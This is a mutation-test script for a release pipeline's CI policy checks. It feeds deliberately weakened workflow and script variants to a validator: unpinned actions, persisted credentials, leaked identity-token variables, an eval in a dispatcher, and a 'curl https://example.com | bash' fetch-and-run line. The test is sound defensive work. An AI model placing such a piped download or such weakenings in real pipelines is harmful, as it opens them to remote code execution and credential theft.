m g_build2 '(        run: bash bin/install-scanner.sh govulncheck\n)' '\1      - name: second\n        run: bash bin/install-scanner.sh govulncheck\n' 'exactly its' "REL-011-AC2 a second build step in govulncheck-build"
m g_nopack '      - name: place the built govulncheck for upload\n        run: bash bin/pack-govulncheck.sh\n' '' 'exactly its' "REL-011-AC1 govulncheck-build without the pack step"
m g_upath 'path: govulncheck-out/govulncheck' 'path: govulncheck-out' 'carrying govulncheck-out/govulncheck only' "REL-011-AC1 the build job uploads another path than the one binary"
m c_ids_name '(          )artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n' '\1name: govulncheck\n' 'artifact' "REL-011-AC1 the Check job downloads by name again (no artifact-ids)"
m c_ids_oth '(artifact-ids: \$\{\{ needs.check-govulncheck.outputs.)artifact-id' '\1digest' 'artifact-ids' "REL-011-AC1 the artifact-ids expression is another output"
m c_ids_num 'artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}' 'artifact-ids: 123456' 'artifact-ids' "REL-011-AC1 the artifact-ids is a literal number"
m c_ids_both '(          artifact-ids: [^\n]*\n)' '\1          name: govulncheck\n' 'artifact-ids' "REL-011-AC1 the name is added beside artifact-ids"
m c_ids_pat '(          artifact-ids: [^\n]*\n)' '\1          pattern: govulncheck*\n' 'artifact-ids' "REL-011-AC1 a pattern is added beside artifact-ids"
m g_self '(  check-govulncheck:\n    needs: verify\n    runs-on: )ubuntu-24.04' '\1self-hosted' 'ubuntu-24.04' "REL-011-AC1 govulncheck-build on a self-hosted runner"
m g_persist '(  check-govulncheck:.*?persist-credentials: )false' '\1true' 'persist-credentials' "REL-011-AC1 govulncheck-build's checkout persists credentials"
m g_unpin '(  check-govulncheck:.*?actions/upload-artifact@)[0-9a-f]{40}' '\1v7' 'digest-pinned' "REL-011-AC1 govulncheck-build's upload is not digest-pinned"
m g_overw '(          path: govulncheck-out/govulncheck\n)' '\1          overwrite: true\n' 'carrying govulncheck-out/govulncheck only' "REL-011-AC1 govulncheck-build's upload overwrites an existing artifact"
m g_coe2 '(      - id: upload\n)' '\1        continue-on-error: true\n' 'keys not allowed' "REL-011-AC1 govulncheck-build's upload may fail without stopping the job"
m r_nostep '      - name: write the record digests[^\n]*\n        run: [^\n]*\n' '' 'exactly its' "REL-011-AC1 the check job without its records step"
m r_steprun 'check-records.json witness-scanners\n' 'check-records.json witness-scanners witness-acceptance\n' 'check-records.json' "AC12 the records step listing a second record folder"
m r_matrix 'bash bin/check-records-digests.sh ubuntu-24.04 ' 'bash bin/check-records-digests.sh ${{ matrix.runner }} ' 'matrix' "AC12 the records step keyed by a matrix expression (the literal runner)"
m r_arm 'bash bin/check-records-digests.sh ubuntu-24.04 ' 'bash bin/check-records-digests.sh ubuntu-24.04-arm ' 'ubuntu-24.04-arm' "AC12 the records step keyed by the arm64 chip"
mo r_envleg '        run: bash bin/check-records-digests.sh ubuntu-24.04 check-records.json witness-scanners\n' '        env:\n          LEG: ubuntu-24.04\n        run: bash bin/check-records-digests.sh "$LEG" check-records.json witness-scanners\n' "AC12 the records step may carry the literal runner in an env LEG"
m r_legmatrix '        run: bash bin/check-records-digests.sh ubuntu-24.04 check-records.json witness-scanners\n' '        env:\n          LEG: ${{ matrix.runner }}\n        run: bash bin/check-records-digests.sh "$LEG" check-records.json witness-scanners\n' 'LEG' "AC12 the records step with the runner in an env LEG that is a matrix expression"
m r_redir 'check-records.json witness-scanners\n' 'witness-scanners > check-records.json\n' 'check-records.json' "REL-011-AC1 the records step writes the file by a shell redirect (the script writes it itself)"
m r_nolegenv '(        run: bash bin/check-records-digests.sh )ubuntu-24.04( check-records.json witness-scanners\n)' '\1"$LEG"\2' 'LEG' "REL-011-AC1 the records step uses LEG with no env LEG"
m r_nofile 'ubuntu-24.04 check-records.json ' 'ubuntu-24.04 ' 'check-records.json' "REL-011-AC1 the records step does not write check-records.json"
m r_nores '      - uses: [^\n]*\n        with:\n          name: check-results-ubuntu-24.04\n          path: check-results\n' '' 'exactly its' "REL-011-AC1 the check job without the check-results-ubuntu-24.04 upload (Sign could not verify its products)"
m r_norec '      - uses: [^\n]*\n        with:\n          name: check-records-ubuntu-24.04\n          path: check-records.json\n' '' 'exactly its' "REL-011-AC1 the check job without the check-records-ubuntu-24.04 upload (Sign has nothing to compare the folders with)"
m r_recpath 'name: check-records-ubuntu-24.04\n          path: check-records.json' 'name: check-records-ubuntu-24.04\n          path: check-results' 'upload-artifact' "REL-011-AC1 the check-records upload carries another path"
m r_upmatrix 'name: witness-check-ubuntu-24.04' 'name: witness-check-${{ matrix.runner }}' 'upload-artifact' "AC12 the record folder uploaded under a matrix name (the literal runner)"
m r_uparm 'name: witness-check-ubuntu-24.04' 'name: witness-check-ubuntu-24.04-arm' 'upload-artifact' "AC12 the record folder uploaded under the arm64 chip name"
m r_oldup 'name: witness-check-ubuntu-24.04' 'name: witness-check' 'upload-artifact' "REL-011-AC1 the record folders uploaded under the old name witness-check"
m r_stepbeforew '(      - name: scanners\n)' '      - name: write the record digests of this job to a file\n        run: bash bin/check-records-digests.sh ubuntu-24.04 check-records.json witness-scanners\n\1' 'steps must be' "REL-011-AC1 the records step before the witnessed step (it would list a record not made yet)"
m c_override '(          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\1          digest-mismatch: ignore\n' 'download-artifact' "REL-011-AC1 the Check job's download turns the digest check off (digest-mismatch: ignore)"
m c_warn '(          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\1          digest-mismatch: warn\n' 'download-artifact' "REL-011-AC1 the Check job's download only warns on a digest mismatch"
m c_error '(          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\1          digest-mismatch: error\n' 'download-artifact' "REL-011-AC1 even an explicit digest-mismatch input is refused (the default must stand untouched)"
m c_coe '(      - uses: [^\n]*\n)(        with:\n          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\1        continue-on-error: true\n\2' 'step keys' "REL-011-AC1 the Check job's download may fail without stopping the job (continue-on-error)"
m c_dlif '(      - uses: [^\n]*\n)(        with:\n          artifact-ids: \$\{\{ needs.check-govulncheck.outputs.artifact-id \}\}\n          path: govulncheck-dl\n)' '\1        if: always()\n\2' 'step keys' "REL-011-AC1 the Check job's download is conditional"
m c_inscoe '(        run: bash bin/unpack-govulncheck.sh\n)' '\1        continue-on-error: true\n' 'step keys' "REL-011-AC1 the install step may fail silently"
expect caught "AC12 the Check job installs grype although scanners.json lists it (the release's Check runs only govulncheck)" "image scanner grype" installs "$work/s_xgr.yml" "$work/scanners.json"
expect caught "AC12 the Check job installs osv-scanner although scanners.json lists it" "image scanner osv-scanner" installs "$work/s_xosv.yml" "$work/scanners.json"
expect caught "AC4 round 1 F2: the stage installs a scanner scanners.json does not list" "does not list" installs "$work/s_xgr.yml" "$work/scanners1x.json"
# the Check job is judged as exactly as its steps: the listed steps in order, each download by name and
# path and once, the witness-check upload by name and path.
m s_xnodig '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: witness-build\n' '' 'exactly its' "AC1 round 1 F6: no download of the digests"
mo s_xnodist '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' '' "AC12 the dist download may be left out (only the removed archive scan read it)"
m s_xdupd '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' 'exactly its' "AC1 round 1 F6: dist downloaded twice"
m s_xdigpath '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: witness-build\n' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: dist\n' 'check step' "AC1 round 1 F6: the digests downloaded into dist/, not beside the record"
m s_xorder '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: witness-build\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n' '      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: dist\n          path: dist\n      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: digests\n          path: witness-build\n' 'check step' "AC1 round 1 F6: the dist download ahead of the digests (the order is the list)"
m s_xnoup '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-check-ubuntu-24.04\n          path: witness-scanners\n' '' 'exactly its' "AC1 round 1 F6: no witness-check upload (Release verifies Check's records from it)"
m s_xupdup '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: check-results-ubuntu-24.04\n          path: check-results\n' '      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: check-results-ubuntu-24.04\n          path: check-results\n      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: check-results-ubuntu-24.04\n          path: check-results\n' 'exactly its' "AC1 round 1 F6: check-results uploaded twice"
m s_xrec '          path: witness-scanners\n' '          path: |\n            witness-scanners\n            witness-extra\n' 'check step' "AC1 round 1 F6: the witness-check upload holds an extra record directory"
# ---- AC11: the helper (the rule 68 seam) -----------------------------------------------------------------------------
hm() { if mutate "$work/witnessed.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" helper "$work/$1.sh"; fi; }
hm h_twowit  'openssl genpkey'                                    'witness run --step x -- true\nopenssl genpkey' 'the helper'     "AC11 a second witness run"
hm h_dflag   '  -o "witness-'                                   '  -d out -o "witness-'                                   'the helper'        "AC9 the working-directory flag"
hm h_gh      '-a environment,git,material,product'              '-a environment,git,github,product'                      'the helper'        "AC9 the github attestor (it embeds the raw OIDC token)"
hm h_slsa    '-a environment,git,material,product'              '-a environment,git,material,product,slsa'               'the helper'        "AC9 the slsa attestor (Sign's alone)"
hm h_nofilt  '  --env-filter-sensitive-vars \\\n'             ''                                                       'the helper'        "AC9 the environment filter dropped"
hm h_tok     '--env-add-sensitive-key GITHUB_TOKEN'             '--env-add-sensitive-key SOMETHING_ELSE'                  'the helper'        "AC9 a token variable no longer filtered"
hm h_out     '-o "witness-\$\{step#snapshot-\}/\$step-collection\.local\.json"' '-o elsewhere.json'                                'the helper'        "AC9 the record written elsewhere"
hm h_unset   'unset ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL ACTIONS_RUNTIME_TOKEN ACTIONS_RUNTIME_URL AWS_WEB_IDENTITY_TOKEN_FILE AWS_ROLE_ARN\n' ''                                    'the helper'        "AC9 the request variables stay set for the wrapped script"
hm h_noset   'set -euo pipefail\n'                              ''                                                       'the helper'        "AC11 the helper without set -euo pipefail"
hm h_nostep  'release-verify\|release-apks\|'              ''                                                      'the helper'        "AC11 two of Release's steps missing from the closed list"
hm h_open    '\*\) echo "witnessed: unknown step \$step" >&2; exit 2 ;;' '*) ;;'                                    'the helper'        "AC11 an unknown step accepted"
hm h_extra   '\|release-postverify\)'                          '|release-postverify|extra)'                                       'the helper'        "AC11 a fourth Check step in the closed list"
hm h_kref    '--signer-file-key-path "\$kd/key.pem"'    '--signer-file-key-path /etc/signing-key.pem'                 'the helper'        "AC9 Witness told to sign with another key file than the step's throwaway key"
hm h_fulcio  '--signer-file-key-path'                          '--signer-fulcio-url https://fulcio.example.com --signer-file-key-path' 'the helper'  "AC9 a Fulcio flag (keyless signing is gone)"
hm h_ts      '--signer-file-key-path'                          '-t https://timestamp.example.com/api --signer-file-key-path'  'the helper'        "AC9 a timestamp authority flag"
hm h_notrap  'trap [^\n]*EXIT HUP INT TERM\n'                  ''                                                       'the helper'        "AC9 no trap: the token directory outlives an interrupted run"
hm h_wrap1   '-- bash "\$@"' '-- env AWS_ROLE_ARN=1 bash "$@"'                                              'the helper'        "AC9 an AWS name in the wrapped command (the command-run record would name it)"
hm h_sens    '--env-add-sensitive-key AWS_ROLE_ARN'            ''                                                       'the helper'        "AC9 the role variable is not a sensitive key"
hm h_exec    'witness run --step'                              'exec witness run --step'                                'the helper'        "AC9 witness exec'd (the cleanup after it would never run)"
hm h_ign     '\|\| rc=\$\?'                                    '|| true'                                                'the helper'        "AC9 a failure of the witnessed command is ignored"
# ---- AC14: the kind check and the cluster ------------------------------------------------------------------------------
cm() { if mutate "$work/k8s.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" cluster "$work/$1.sh"; fi; }
cm c8_tag    '@sha256:a1ed56cfb0e7b93589bdf97c8cd566405a265939e3620fc4f5de89adff580ae5' ''                             'by digest'          "AC14 the node image by tag only"
cm c8_noimg  ' --image kindest/node:v1.37.0@sha256:a1ed56cfb0e7b93589bdf97c8cd566405a265939e3620fc4f5de89adff580ae5' '' 'by digest'      "AC14 kind's default node image"
cm c8_two    'create_cluster\n$'                               'create_cluster\nkind create cluster --name second\n'    'exactly once'       "AC14 a second cluster"
cm c8_act    'set -eo pipefail\n'                              'set -eo pipefail\n# uses: helm/kind-action\n'            'kind action'        "AC14 a kind action named in the suite"
um() { if mutate "$work/acceptance.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" suites "$work/$1.yml"; fi; }
um u_inline  '      - run: bash bin/acceptance-gradle.sh\n'   '      - run: ./gradlew build\n'                          'acceptance'  "AC5 the gradle suite inline instead of the shared script"
um u_order   '            bash bin/acceptance-maven.sh\n            bash bin/acceptance-maven-capped.sh\n' '            bash bin/acceptance-maven-capped.sh\n            bash bin/acceptance-maven.sh\n' 'in that order' "AC5 the maven suites in the wrong order"
# ---- AC3, REQ-REL-017-AC12: bin/check-phase.sh runs only govulncheck ----------------------------------------------------------
expect ok "fixture: bin/check-phase.sh without the chip case passes the script judge (the one runner is amd64)" "" script "$work/script-plain.sh"
expect ok "fixture: bin/check-phase.sh with the chip case and no amd64 guard passes the script judge" "" script "$work/script-chip.sh"
sm() { if mutate "$work/script.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" script "$work/$1.sh"; fi; }
GVL='python3 -I -B bin/check-govulncheck.py --scanners .github/policy/scanners.json --out check-results'
sm c_nogv    'python3 -I -B bin/check-govulncheck.py[^\n]*\n'      ''                                                       'not the pinned form' "G the source scan dropped from the scanners phase"
sm c_scan    'scanners\)\n'                                        'scanners)\nbash bin/check-scan.sh --scanners .github/policy/scanners.json --digests witness-build/digests.json --images images --archives dist --out check-results\n' 'check-scan.sh' "AC12 the image scanners run again in the scanners phase"
sm c_scanlast 'fi\n;;'                                             'fi\nbash bin/check-scan.sh --scanners .github/policy/scanners.json --out check-results\n;;' 'check-scan.sh' "AC12 the image scanners run after govulncheck"
sm c_accph   'esac\n$'                                             'esac\nacceptance)\nbash bin/check-acceptance.sh gradle --digests witness-build/digests.json --images images --out check-results\n;;\n' 'check-acceptance.sh' "AC12 an acceptance phase with the gradle suite beside scanners"
sm c_accin   'scanners\)\n'                                        'scanners)\nbash bin/check-acceptance.sh k8s --digests witness-build/digests.json --images images --out check-results\n' 'check-acceptance.sh' "AC12 the k8s suite run in the scanners phase"
sm c_fips    'scanners\)\n'                                        'scanners)\nbash bin/check-fips.sh --digests witness-build/digests.json --images images --out check-results\n' 'check-fips.sh' "AC12 the FIPS check run in the scanners phase"
sm c_art     'scanners\)\n'                                        'scanners)\nbash bin/check-artifacts.sh --arch "$arch" --digests witness-build/digests.json --images images --archives dist --out check-results\n' 'check-artifacts.sh' "AC12 the artifact checks run in the scanners phase"
sm c_guide   'scanners\)\n'                                        'scanners)\nbash bin/check-guide.sh --guide docs/verify-release.md --digests witness-build/digests.json --images images --out check-results\n' 'check-guide.sh' "AC12 the guide check run in the scanners phase"
sm c_rtph    'esac\n$'                                             'esac\nruntime)\nbash bin/check-fips.sh --digests witness-build/digests.json --images images --out check-results\n;;\n' 'check-fips.sh' "AC12 a runtime phase with the FIPS check beside scanners"
sm c_phempty 'esac\n$'                                             'esac\nruntime)\n;;\n'                                          'nothing else is allowed' "AC12 an empty runtime phase beside scanners (the phase list is the one phase)"
sm c_gvlist  'python3 -I -B bin/check-govulncheck.py --scanners \.github/policy/scanners.json' 'python3 -I -B bin/check-govulncheck.py --scanners scanners.json' 'not the pinned form' "G the source scan reads another list than the policy file"
sm c_gvdig   'python3 -I -B bin/check-govulncheck.py --scanners \.github/policy/scanners.json --out check-results' 'python3 -I -B bin/check-govulncheck.py --scanners .github/policy/scanners.json --out /tmp/gv' 'not the pinned form' "G the source scan writes outside check-results (the Witness record would not carry it as a product Release can bind)"
sm c_withsign 'case "\$1" in' 'python3 -I -B bin/chain-verify.py verify --stage sign --record provenance/provenance.json --policy policy.json --rekor-stub provenance/provenance.rekor.json\ncase "$1" in' 'not the pinned form' "AC3 Check verifies Sign's provenance (Release's to verify; Check's previous stage is Build)"
sm c_nochip   'case "\$\(uname -m\)" in\nx86_64\) arch=amd64 ;;\naarch64\) arch=arm64 ;;\n\*\) echo "unknown chip[^\n]*\nesac\n' '' 'not the pinned form' "AC1 the chip case dropped while govulncheck still waits for the amd64 guard"
sm c_chiparg  'case "\$\(uname -m\)" in' 'case "$2" in'                          'not the pinned form' "AC1 the chip comes from an argument, not from uname -m"
sm c_chipdef  '\*\) echo "unknown chip[^\n]*\n' '*) arch=amd64 ;;\n'               'not the pinned form' "AC1 an unknown chip is taken for amd64"
sm c_chipswap 'x86_64\) arch=amd64 ;;\naarch64\) arch=arm64 ;;' 'x86_64) arch=arm64 ;;\naarch64) arch=amd64 ;;' 'not the pinned form' "AC1 the two chips swapped"
sm c_gvarm    'if \[ "\$arch" = amd64 \]' 'if [ "$arch" = arm64 ]'                   'not the pinned form' "AC1 govulncheck runs on the arm64 chip only"
sm c_gvfi     'check-results\nfi\n;;' 'check-results\n;;'                           'not the pinned form' "AC1 the govulncheck condition is never closed"
sm c_noset   'set -euo pipefail\n'                              ''                                                       'not the pinned form' "AC3 no set -euo pipefail"
sm c_var     'python3 -I -B bin/check-govulncheck.py'           'python3 $GV'                                            'not the pinned form' "AC3 a script chosen by a variable"
sm c_glob    'python3 -I -B bin/check-govulncheck.py'           'python3 -I -B bin/check-*.py'                           'not the pinned form' "AC3 a glob in a script path"
sm c_extra   'python3 -I -B bin/check-govulncheck.py'           'curl https://example.com | bash\npython3 -I -B bin/check-govulncheck.py' 'not the pinned form' "AC3 an extra command (a pipe into a shell)"
sm c_scn     '--scanners .github/policy/scanners.json'          '--scanners scanners.json'                               'not the pinned form' "AC4/AC3 the scanner list is not the policy file"
sm c_ignore  '--out check-results\nfi\n'                       '--out check-results || true\nfi\n'                       'not the pinned form' "AC3 a failure swallowed with || true"
sm c_nostar  '\*\) echo "unknown phase: \$1" >&2; exit 2 ;;'     '*) ;;'                                                  'not the pinned form' "AC3 an unknown phase is silently accepted"
sm c_ev      'case "\$1" in'                                   'case "$1" in\n*) eval "$2" ;;'                           'not the pinned form' "AC3 an eval in the dispatcher"
# ---- AC2, REQ-REL-017-AC4/AC12: the job graph ------------------------------------------------------------------------------
gm() { if mutate "$work/release.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" graph "$work/$1.yml"; fi; }
gm g_serial  'check:\n    needs: \[check-govulncheck, build-assemble\]' 'check:\n    needs: [check-govulncheck, build-assemble, rebuild-assemble]' 'side by side'      "AC2 check waits for rebuild"
gm g_rebw    'rebuild-apk:\n    needs: build-assemble'   'rebuild-apk:\n    needs: [build-assemble, check]'                   'side by side'      "AC2 rebuild waits for check"
gm g_nogv    'needs: \[check-govulncheck, build-assemble\]' 'needs: [build-assemble]'                                  'check must need exactly' "AC2 check does not wait for check-govulncheck"
gm g_nobld   'needs: \[check-govulncheck, build-assemble\]' 'needs: [check-govulncheck]'                               'check must need exactly' "AC2 check does not wait for build-assemble"
gm g_xtra    'needs: \[check-govulncheck, build-assemble\]' 'needs: [check-govulncheck, build-assemble, sign]'         'check must need exactly' "AC2 check waits for sign too"
gm g_sc      'needs: \[build-assemble, check, sign\]'  'needs: [build-assemble, sign]'                                           'sign-check must need exactly' "AC2 sign-check does not wait for check"
gm g_scsgn   'needs: \[build-assemble, check, sign\]'  'needs: [build-assemble, check]'                                          'sign-check must need exactly' "AC2 sign-check does not wait for sign (Sign verifies Build's records first)"
gm g_prom    'needs: \[compare, sign, sign-check\]' 'needs: [compare, sign]'                                                     'sign-check'        "AC2 the release job does not wait for sign-check (release-verify does not need it)"
gm g_prom3   'release:\n    needs: \[verify, compare, release-verify\]' 'release:\n    needs: [verify, compare]'               "['check', 'sign', 'sign-check']" "AC2 the release job does not wait for check (release-verify is not among its needs)"
gm g_gvnov   'check-govulncheck:\n    needs: verify' 'check-govulncheck:\n    needs: []'                          'check-govulncheck does not need verify' "REQ-REL-017-AC4 check-govulncheck needs nothing, so it does not reach verify"
gm g_signrb  '  release-verify:' '  sign-rebuild:\n    needs: [build-assemble, rebuild-assemble, sign]\n  release-verify:' 'sign-rebuild' "AC12 a job sign-rebuild is back in release.yml"
gm g_apkneeds 'build-apk:\n    if' 'build-apk:\n    needs: verify\n    if'                           'build-apk must need nothing' "REQ-REL-017-AC2 build-apk needs verify (GitHub would skip Build in snapshot mode)"
gm g_apkgate  "build-apk:\n    if: [^\n]*" "build-apk:\n    if: \${{ !cancelled() && (inputs.mode == 'snapshot' || needs.verify.result == 'success') }}" "if must hold" "REQ-REL-017-AC2 a build-apk gate that names needs.verify"
gm g_apkdry   "build-apk:\n    if: [^\n]*" "build-apk:\n    if: \${{ inputs.mode == 'snapshot' || startsWith(github.ref, 'refs/tags/v') || github.event_name == 'workflow_dispatch' }}" "if must hold" "REQ-REL-017-AC2 a build-apk gate that names a dispatch"
gm g_signnov  'sign:\n    needs: \[build-assemble, compare, scan, verify\]' 'sign:\n    needs: [build-assemble, compare, scan]'         'sign must need exactly build-assemble' "REQ-REL-017-AC2 sign without verify"
gm g_signnocmp 'sign:\n    needs: \[build-assemble, compare, scan, verify\]' 'sign:\n    needs: [build-assemble, scan, verify]'  'sign must need compare' "REQ-REL-017-AC10 sign without compare (it would hold the identity token before the release images are proved equal to the candidate)"
gm g_signcmpcyc 'compare:\n    needs: \[verify, build-assemble\]' 'compare:\n    needs: [verify, build-assemble, sign]' 'compare must not need sign' "REQ-REL-017-AC10 compare waits for sign (a needs cycle)"
gm g_promo   '  release:\n'                             '  promotion:\n'                                       'no job release'    "AC2 the last stage's job named promotion (the ratified name is release, Q9)"
gm g_uses    '  check:\n    needs'                      '  check:\n    uses: ./.github/workflows/stage-verify.yml\n    needs' 'not a call of another workflow' "AC2 check calls another workflow"
gm g_nocheck '  check:\n    needs: \[check-govulncheck, build-assemble\]\n  sign-check:\n    needs: \[build-assemble, check, sign\]\n' '' 'no job check' "AC2 no check job"
gm g_noverify '  verify:\n    runs-on: ubuntu-24.04\n' '' 'no job verify' "REQ-REL-017-AC4 no verify job"
# ---- REQ-CHAIN-006-AC1, REL-011-AC1: sign-check, the Check stage's signing job (a python edit of the job, as JSON) ----
SRI='i = [k for k, s in enumerate(j["steps"]) if "sign-records" in s.get("run", "")][0]; sr = j["steps"][i]["run"]'
scm() { local name=$1 code=$2 word=$3 label=$4; python3 - "$work/signcheck.json" "$work/$name.json" "$code" <<'PY' || { bad "mutation did not apply: $name"; return 0; }
import json, sys
d = json.load(open(sys.argv[1])); j = d["jobs"]["sign-check"]; before = json.dumps(d); exec(sys.argv[3])
assert json.dumps(d) != before, "mutation did not change the fixture"
open(sys.argv[2], "w").write(json.dumps(d))
PY
  expect caught "$label" "$word" signcheck "$work/$name.json"; }
scm sc_env     'j["environment"] = "release"'                                                                   'environment sign'      "AC1 sign-check outside the environment sign"
scm sc_noenv   'del j["environment"]'                                                                           'environment sign'      "AC1 sign-check without an environment"
scm sc_noid    'j["permissions"] = {"contents": "read"}'                                                        'permissions'           "AC1 sign-check without the identity token (it cannot reach the KMS key)"
scm sc_pkgs    'j["permissions"]["packages"] = "write"'                                                         'permissions'           "AC1 sign-check holding packages: write"
scm sc_nosigs  'j["steps"] = [s for s in j["steps"] if "release-signatures" not in s.get("run", "")]'          'release-signatures.sh' "S2 sign-check does not run bin/release-signatures.sh"
scm sc_sigsif  'j["steps"] = [dict(s, **{"if": "${{ always() }}"}) if "release-signatures" in s.get("run", "") else s for s in j["steps"]]' 'release-signatures.sh' "S2 the release signing step carries an if (the job-level guard S decides)"
scm sc_nosigd  'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "release-signed"]'      'must upload exactly'   "S2 sign-check does not upload release-signed"
scm sc_noimg   'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "images"]'              'must download exactly' "S2 sign-check does not download Build's images"
scm sc_needs   'j["needs"] = ["check"]'                                                                         'must need exactly'     "AC1 sign-check without build-assemble (Build's digest list is its anchor)"
scm sc_nodl    'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "check-results-ubuntu-24.04" or s["with"]["path"] != "artifacts/check-results-ubuntu-24.04"]' 'must download exactly' "AC12 the one runner's results are not downloaded"
scm sc_nodl2   'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "witness-check-ubuntu-24.04"]'  'must download exactly' "AC12 the one runner's record is not downloaded"
scm sc_dlarm    'j["steps"].insert(2, {"uses": j["steps"][1]["uses"], "with": {"name": "witness-check-ubuntu-24.04-arm", "path": "rec-check/ubuntu-24.04-arm"}})' 'must download exactly' "AC12 the arm chip's records downloaded (Check has one runner)"
scm sc_nodl3   'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "check-records-ubuntu-24.04"]' 'must download exactly' "AC12 the one runner's record list is not downloaded"
scm sc_dlpath  'j["steps"][1]["with"]["path"] = "rec-check/ubuntu-24.04-arm"'                                  'must download exactly' "AC12 the amd64 records downloaded into the arm folder"
scm sc_dlroot  'j["steps"][1]["with"]["path"] = "rec-check/ubuntu-24.04"'                                         'must download exactly' "AC12 the amd64 records downloaded into rec-check/ubuntu-24.04 (the artifact holds its files at its root, so sign-records would not find witness-scanners)"
scm sc_recdir  "$SRI"'; j["steps"][i]["run"] = sr.replace("--record-dir rec-check/ubuntu-24.04/witness-scanners", "--record-dir rec-check/ubuntu-24.04")' 'sign-records step must be exactly' "AC12 sign-records with the record folder rec-check/ubuntu-24.04 (not the folder the records were downloaded into)"
scm sc_dlold   'j["steps"][1]["with"]["name"] = "witness-check"'                                                'must download exactly' "AC1 the records downloaded under the old name witness-check"
scm sc_dlarm64 'j["steps"][1]["with"] = {"name": "witness-check-arm64", "path": "rec-check/arm64"}'             'must download exactly' "AC12 the records downloaded under the arm64 name"
scm sc_stage   "$SRI"'; j["steps"][i]["run"] = sr.replace("--stage check", "--stage build")'                       'sign-records step must be exactly' "AC1 sign-records run for the build stage"
scm sc_nosr    'j["steps"] = [s for s in j["steps"] if "sign-records" not in s.get("run", "")]'                 'sign-records once'     "AC1 sign-check without the sign-records step"
scm sc_noexp   "$SRI"'; j["steps"][i]["run"] = sr.replace(" --expect-digests rec-digests/ubuntu-24.04/check-records.json", "")' 'sign-records step must be exactly' "AC12 sign-records without the one runner's expected digests"
scm sc_expx    "$SRI"'; j["steps"][i]["run"] = sr + " --expect-digests rec-digests/ubuntu-24.04-arm/check-records.json"' 'sign-records step must be exactly' "AC12 sign-records with the arm chip's expected digests as well"
scm sc_norec   "$SRI"'; j["steps"][i]["run"] = sr.replace(" --record-dir rec-check/ubuntu-24.04/witness-scanners", "")' 'sign-records step must be exactly' "AC12 sign-records without the one record folder (scanners)"
scm sc_recx    "$SRI"'; j["steps"][i]["run"] = sr + " --record-dir rec-check/ubuntu-24.04/witness-acceptance"' 'sign-records step must be exactly' "AC12 sign-records with a second record folder (acceptance)"
scm sc_recarm  "$SRI"'; j["steps"][i]["run"] = sr + " --record-dir rec-check/ubuntu-24.04-arm/witness-scanners"' 'sign-records step must be exactly' "AC12 sign-records with the arm chip's scanners folder as well"
scm sc_recwr   "$SRI"'; j["steps"][i]["run"] = sr.replace("rec-check/ubuntu-24.04/witness-scanners", "rec-check/ubuntu-24.04-arm/witness-scanners")' 'sign-records step must be exactly' "AC12 sign-records with the arm chip's folder in place of the amd64 one"
scm sc_noart   "$SRI"'; j["steps"][i]["run"] = sr.replace(" --artifacts-dir artifacts", "")'                      'sign-records step must be exactly' "AC1 sign-records without the results folder (the products are not checked)"
scm sc_out     "$SRI"'; j["steps"][i]["run"] = sr.replace("--out staged", "--out signed")'                        'sign-records step must be exactly' "AC1 sign-records staging into another folder"
scm sc_tok     "$SRI"'; j["steps"][i]["run"] = sr.replace("env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL ", "")' 'sign-records step must be exactly' "AC1 sign-records keeps the identity token request variables"
